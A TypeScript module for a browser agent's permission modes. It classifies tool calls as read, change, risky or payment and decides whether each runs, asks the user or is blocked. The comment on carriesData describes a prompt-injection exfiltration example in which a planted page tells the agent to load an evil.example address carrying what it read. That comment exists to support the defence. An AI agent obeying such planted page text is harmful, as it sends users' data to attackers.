/**
 * Permission modes (spec 7.4). Every tool call is classified, then the mode and any site rule
 * decide whether it runs, waits for the user, or is blocked.
 *
 *   read     looking around: navigate, snapshot, scroll, read-only REPL
 *   change   ordinary steps, everything not named below: typing, choosing, dragging, "Next", "Submit
 *            answer", "Continue to your details", a button that opens a form or a menu
 *   risky    the point of no return: it reaches other people, cannot be undone, gives access, hands
 *            in something final, or commits to a booking. In Guard these get a second look against
 *            what the user asked for (guard-check.ts), and a card only when that does not settle it.
 *   payment  the click that spends money, or changes a password: always asks, even in Skip.
 *
 * Judged by facts of the page as well as words: "Book" on a page with no way to pay opens a form,
 * and "Reply" with nothing written opens a box. sign_in and fill_code are ordinary changes
 * (fill-tools.ts, fillKind): the logins are the user's own.
 */

import { appTool } from "../apps/index";
import type { ToolCall } from "../models/types";
import { advances, changesPassword, effectOf, isOpener, isWallet, moneyOf, type Effect } from "./guard-words";

export type { Effect } from "./guard-words";
export type Mode = "ask" | "guard" | "skip";
export type Kind = "read" | "change" | "risky" | "payment";
export type SiteRule = "allow" | "ask" | "never";
export type Decision = "run" | "ask" | "block";
/** A call's kind, and for a risky one what makes it so. */
export type Judgement = { kind: Kind; effect?: Effect };
/**
 * `expanded` is set when the element opens and closes something, such as a menu. `editable` is
 * false when the focus is the page itself or an element that takes no typing (a game's canvas).
 */
export type Target = { role: string; name: string; expanded?: boolean; editable?: boolean };

/**
 * The field Enter acts in, read from the page (enter-field.ts): its own words (placeholder, name,
 * id), whether it is a multi-line editor, whether it sits in a search form, the label of the
 * button Enter would press, whether its form posts, and whether it is a spreadsheet's cell editor or
 * Name box, where Enter commits the cell or jumps to it.
 */
export type EnterField = { words: string; multiline: boolean; search: boolean; submit: string; post: boolean; cell?: boolean };

/**
 * What the page around an action looks like (page-facts.ts). `payment`: it shows a way to pay.
 * `draft`: something is written in a text box, that a Reply or Post would send; undefined when not
 * known. `cart`: a shopping cart. `file`: whose file an upload sends. `linked`: the address is a
 * link on a page the agent has open, so it carries nothing the agent added.
 */
export type PageContext = {
  payment?: boolean; passwordChange?: boolean; draft?: boolean; cart?: boolean;
  field?: EnterField; confirm?: string | null; file?: "made" | "secret" | "other"; linked?: boolean;
};

// A batch or script is judged action by action as it runs (agent/session.ts callTool), so the batch itself is a read.
// The REPL runs in a read-only sandbox (src/page/repl.ts); writes go through the other tools.
const READ_TOOLS = new Set(["navigate", "snapshot", "find", "screenshot", "scroll", "hover", "wait_for", "back", "tabs", "open_tab", "switch_tab", "close_tab", "sub_profile", "downloads", "read_download", "batch", "script", "read_pages", "done", "read_document", "network", "repl"]);
/** Tools that load an address: a read only while the address carries no payload (carriesData). */
const URL_TOOLS = new Set(["navigate", "open_tab", "read_document"]);
/** Changes whatever they act on: a file in the chat's own folder touches nothing outside it (spec 7.4). */
const CHANGE_TOOLS = new Set(["write_file", "save_pdf", "make_zip", "select"]);
/**
 * Reads that touch no page, so a site's "never" rule does not stop them: without this, an agent
 * whose tab sits on a blocked site could not even finish.
 */
export const OFF_PAGE = new Set(["done", "tabs", "switch_tab", "downloads", "read_download", "batch", "script", "read_pages"]);
const MAX_QUERY = 200;
const MAX_QUERY_VALUE = 120;

const SEARCHY = /search|find|filter|lookup/i;
/** Boxes whose Enter sends to other people: a message, comment, reply or post. "Post code" and "Postal code" are addresses. */
const COMPOSER = /\b(message|comment|reply|posts?\b(?!\s*code)|tweet|chat\b|dm\b|compose|caption|review|what'?s (on your mind|happening)|write (a|an|your|something)|say something)/i;
/** Editors where Enter starts a new line, whatever else they are called: an email's body, a document. */
const NEW_LINE = /\b(message|email) body\b|\bdocument\b|\btext editor\b|\bdescription\b/i;
/** Roles of single fields that take typing; Enter in one only submits its form, if it has one. */
const FIELDS = new Set(["textbox", "searchbox", "combobox", "spinbutton", "input"]);
/** Roles Enter activates like a click. */
const PRESSABLE = new Set(["button", "link", "menuitem", "tab", "option", "checkbox", "radio", "switch", "treeitem"]);
/** Roles Space activates; on a link it only scrolls the page. */
const SPACE_PRESSES = new Set(["button", "menuitem"]);
/** Toggles that can be native inputs, where Enter also submits their form. */
const TOGGLES = new Set(["checkbox", "radio", "switch"]);
/** Roles whose click only selects an option; the form's own button is what commits it. */
const CHOICES = new Set(["radio", "checkbox", "menuitemradio", "menuitemcheckbox", "option", "tab"]);
/** Roles that act when clicked. */
const ACTS = new Set(["button", "link", "menuitem"]);

const READ: Judgement = { kind: "read" };
const CHANGE: Judgement = { kind: "change" };
const PAYMENT: Judgement = { kind: "payment" };
const risky = (effect: Effect): Judgement => ({ kind: "risky", effect });

const ORDER: Kind[] = ["read", "change", "risky", "payment"];
const stricter = (a: Judgement, b: Judgement): Judgement => (ORDER.indexOf(a.kind) >= ORDER.indexOf(b.kind) ? a : b);

/** judge without the reason, for callers that need only the kind. */
export function classify(call: ToolCall, target?: Target, page: PageContext = {}, drop?: Target): Kind {
  return judge(call, target, page, drop).kind;
}

/** A checkout or a password form, where an action nobody could name asks. */
const guarded = (page: PageContext): boolean => Boolean(page.payment || page.passwordChange);

/**
 * `drop` is where a drag ends (its `to` element). A drag is judged as a click on its source and,
 * when it has one, a click on what it is dropped on; the stricter of the two wins.
 */
export function judge(call: ToolCall, target?: Target, page: PageContext = {}, drop?: Target): Judgement {
  const app = appTool(call.name);
  if (app) return { kind: app.kind(call.args) };
  if (URL_TOOLS.has(call.name)) return carriesData(String(call.args.url ?? "")) && !page.linked ? risky("address") : READ;
  if (READ_TOOLS.has(call.name)) return READ;
  if (CHANGE_TOOLS.has(call.name)) return CHANGE;
  switch (call.name) {
    case "upload":
      // A key, certificate or .env never leaves the Mac without the user, in any mode.
      if (page.file === "secret") return PAYMENT;
      // Upload presses a button that is no file input, to see whether it opens the picker: it is judged as that press too.
      return stricter(page.file === "made" ? CHANGE : risky("upload"), target ? clickKind(target, page) : CHANGE);
    case "fill_card":
      return PAYMENT;
    case "click_at":
      return clickKind(target, page);
    case "type_text":
      // Typing at the focus only fills the field it is in; Enter is what commits.
      return guarded(page) && /\n/.test(String(call.args.text ?? "")) ? PAYMENT : CHANGE;
    case "type":
      return call.args.submit ? enterKind(call, target, page) : CHANGE;
    case "press":
      if (isEnter(call)) return enterKind(call, target, page);
      // Space presses a focused button too.
      return isSpace(call) && target && SPACE_PRESSES.has(target.role) ? clickKind(target, page) : CHANGE;
    case "drag": {
      const source = clickKind(target, page);
      // A drag by pixels (drawing, moving a map, a game, a slider) is judged by what is dragged.
      if (call.args.to === undefined) return source;
      return stricter(source, drop ? clickKind(drop, page) : risky("unknown"));
    }
    case "click": {
      const kind = clickKind(target, page);
      if (!call.args.confirm) return kind;
      // OK on the page's own question is judged by what it asks; an unseen question gets the second look.
      return stricter(kind, page.confirm ? questionKind(page.confirm, page) : risky("unknown"));
    }
    default:
      return risky("unknown");
  }
}

/**
 * An address that could carry data out: a long query and fragment, or one long query value. Text
 * a page planted can tell the agent to open https://evil.example/?d=<what it read>; loading that
 * address sends the data without any click. Ordinary links and searches stay under these lengths,
 * and a longer one gets the second look unless it is a link on a page the agent has open.
 */
export function carriesData(raw: string): boolean {
  const trimmed = raw.trim();
  let url: URL;
  try {
    url = new URL(/^[a-z][a-z0-9+.-]*:/i.test(trimmed) ? trimmed : `https://${trimmed}`);
  } catch {
    return false;
  }
  if (url.search.length + url.hash.length > MAX_QUERY) return true;
  return [...url.searchParams.values()].some((v) => v.length > MAX_QUERY_VALUE);
}

/**
 * Enter in a field. It sends when the field is a message, comment or post box, or an unnamed rich
 * editor (chat boxes send on Enter); otherwise it presses the form's submit button, if there is
 * one, and is judged as a click on that. Searching, places, dates and times are changes. Enter on
 * a focused button or link clicks it. On a page that can take a payment, Enter is judged by the
 * button it presses, and asks when that is not known.
 */
function enterKind(call: ToolCall, target: Target | undefined, page: PageContext): Judgement {
  const { field } = page;
  if (!target) return guarded(page) ? PAYMENT : risky("unknown");
  // Focus on the page or on something that takes no typing: Enter reaches only the page's own key
  // handlers (a game, a slideshow). No field, so nothing is sent.
  if (target.editable === false && !PRESSABLE.has(target.role)) return CHANGE;
  const pressed = field?.submit ? clickKind({ role: "button", name: field.submit }, page) : CHANGE;
  if (PRESSABLE.has(target.role)) return TOGGLES.has(target.role) ? stricter(clickKind(target, page), pressed) : clickKind(target, page);
  const searchField = target.role === "searchbox" || SEARCHY.test(target.name) || Boolean(field?.search);
  if (guarded(page) && !searchField) return field?.submit ? pressed : PAYMENT;
  // A spreadsheet cell or Name box: Enter commits the cell or moves to one, it sends nothing.
  if (field?.cell || searchField || target.role === "combobox") return CHANGE;
  const words = `${target.name} ${field?.words ?? ""}`;
  // Command+Enter and Control+Enter are how editors send; plain Enter there starts a new line.
  if (field?.multiline && isSendCombo(call)) return risky("send");
  if (field?.multiline && NEW_LINE.test(words)) return CHANGE;
  if (COMPOSER.test(words) || (field?.multiline && !target.name.trim())) return risky("send");
  if (field?.multiline) return CHANGE;
  // A field the page would not describe could be a chat box.
  if (!FIELDS.has(target.role) || !field) return risky("unknown");
  // A single-line field that is not a message box only fills in its form (an answer, a name).
  return pressed;
}

/** A day in a date picker starts with its number or name ("11, Wednesday, November 2026. Select as checkout date."). */
const CALENDAR_DAY = /^[^\w$€£¥₹]*(\d{1,2}\b(?!\s*(items?|files?)|[- ]click)|(mon|tues|wednes|thurs|fri|satur|sun)day\b|(january|february|march|april|may|june|july|august|september|october|november|december)\b)/i;
/**
 * A label that asks a question is an FAQ entry that opens its answer ("Where should I submit my
 * transcript?", "Can I pay later?"), not a command.
 */
const QUESTION = /^\s*(how|what|where|when|why|who|which|can|could|do|does|is|are|should|will|may)\b[^?]*\?\W*$/i;

/**
 * A click that changes a password. A link named "Change password" usually opens the form, so a
 * link counts only on the form itself, as a short command: some sites style one as the button.
 */
function sendsPassword(role: string, name: string, page: PageContext): boolean {
  if (role !== "link") return changesPassword(name) || Boolean(page.passwordChange && advances(name));
  return Boolean(page.passwordChange) && (changesPassword(name) || (advances(name) && name.trim().split(/\s+/).length <= 2));
}

function clickKind(target: Target | undefined, page: PageContext): Judgement {
  if (!target?.name.trim()) return namelessKind(target, page);
  const { role, name } = target;
  // "Drop-off at a Best Buy store" is a choice, not a purchase, and a click in a "Comment" box only puts the cursor there.
  if (CHOICES.has(role) || FIELDS.has(role) || CALENDAR_DAY.test(name) || QUESTION.test(name)) return CHANGE;
  if (sendsPassword(role, name, page)) return PAYMENT;
  if (isListing(role, name)) return CHANGE;
  // A menu button only opens its items, each judged when it is clicked; a link opens its page.
  const menu = target.expanded !== undefined;
  if (isWallet(name, role === "link", Boolean(page.payment))) return PAYMENT;
  const money = moneyOf(name, Boolean(page.payment));
  if (money === "pays") return PAYMENT;
  if (money === "books") return menu || (role === "link" && !page.payment) ? CHANGE : risky("book");
  const effect = effectOf(name, page.draft);
  // A Send or Publish that also opens a menu (a split button) can still send.
  if (!effect || (menu && isOpener(name))) return CHANGE;
  // Taking something out of a shopping cart is undone by adding it again.
  return effect === "delete" && page.cart ? CHANGE : risky(effect);
}

/**
 * A click on something with no name: a canvas, a drawing, an icon. It could only send something
 * when something is written, so without that it is a step like any other. On a checkout or
 * password form an unnamed button asks.
 */
function namelessKind(target: Target | undefined, page: PageContext): Judgement {
  if (target && !ACTS.has(target.role)) return CHANGE;
  if (guarded(page)) return PAYMENT;
  return page.draft === false ? CHANGE : risky("unknown");
}

/** The page's own question ("Delete this draft? This can't be undone."), judged sentence by sentence. */
function questionKind(question: string, page: PageContext): Judgement {
  return question
    .split(/(?<=[.?!])\s+/)
    .map((part) => part.replace(/^(are you sure )?((do|would) )?(you )?(want |like )?(to )?/i, "").replace(/\?+$/, "").trim())
    .filter(Boolean)
    .map((name) => clickKind({ role: "button", name }, { ...page, draft: page.draft ?? true }))
    .reduce(stricter, CHANGE);
}

/**
 * The person's own development server: what the agent does there reaches no one else, so its
 * risky actions run like changes. Payments still ask.
 */
export function isLocalHost(host: string): boolean {
  // The test suite serves its fixture pages from 127.0.0.1 and turns this off to exercise the guard.
  if (process.env.PERCH_GUARD_LOCALHOST === "0") return false;
  const h = host.toLowerCase().replace(/^\[|\]$/g, "");
  return h === "localhost" || h.endsWith(".localhost") || h === "::1" || h === "0.0.0.0" || /^127\.\d+\.\d+\.\d+$/.test(h);
}

/**
 * Roles of items in a list or feed (an email row, a search result, an article link), and of whole
 * editors (a spreadsheet's grid), whose name runs everything inside them together.
 */
const LISTINGS = new Set(["link", "row", "gridcell", "listitem", "article", "option", "treeitem", "application", "document", "grid", "treegrid"]);
const COMMAND_WORDS = 6;

/**
 * A long label on a link or row is a listing (an email's subject and preview, a headline), not a
 * command: "Your order is confirmed - We'll send you an update" opens a message, it sends nothing.
 * The same goes for an editor named by its whole toolbar ("Untitled spreadsheet Share File Edit …").
 * Commands are short ("Send", "Delete draft", "Reply all").
 */
function isListing(role: string, name: string): boolean {
  return LISTINGS.has(role) && name.trim().split(/\s+/).length > COMMAND_WORDS;
}

function isEnter(call: ToolCall): boolean {
  return /(^|\+)enter$/i.test(String(call.args.key ?? ""));
}

const isSpace = (call: ToolCall): boolean => /(^|\+)(space| )$/i.test(String(call.args.key ?? ""));

const isSendCombo = (call: ToolCall): boolean => /^(meta|control|ctrl|cmd|command)\+enter$/i.test(String(call.args.key ?? ""));

/** A "never" site is blocked even for reads, so the agent cannot open or read it either. */
export function needsApproval(mode: Mode, kind: Kind, siteRule?: SiteRule): Decision {
  if (siteRule === "never") return "block";
  if (kind === "read") return "run";
  if (siteRule === "ask") return "ask";
  if (kind === "payment") return "ask";
  if (siteRule === "allow") return "run";
  if (mode === "ask") return "ask";
  if (mode === "guard") return kind === "risky" ? "ask" : "run";
  return "run";
}
